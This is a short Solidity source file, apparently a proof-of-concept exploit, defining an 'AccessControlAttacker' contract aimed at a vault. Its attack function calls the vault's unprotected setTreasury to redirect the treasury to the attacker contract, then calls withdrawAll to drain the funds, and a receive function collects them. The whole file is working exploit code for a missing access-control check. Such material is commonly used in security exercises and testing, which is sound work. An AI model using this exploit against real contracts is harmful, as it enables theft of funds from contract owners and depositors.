// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

interface IAccessControlVault {
    function setTreasury(address newTreasury) external;
    function withdrawAll() external;
}

contract AccessControlAttacker {
    IAccessControlVault public vault;

    constructor(IAccessControlVault _vault) {
        vault = _vault;
    }

    function attack() external {
        vault.setTreasury(address(this));
        vault.withdrawAll();
    }

    receive() external payable {}
}
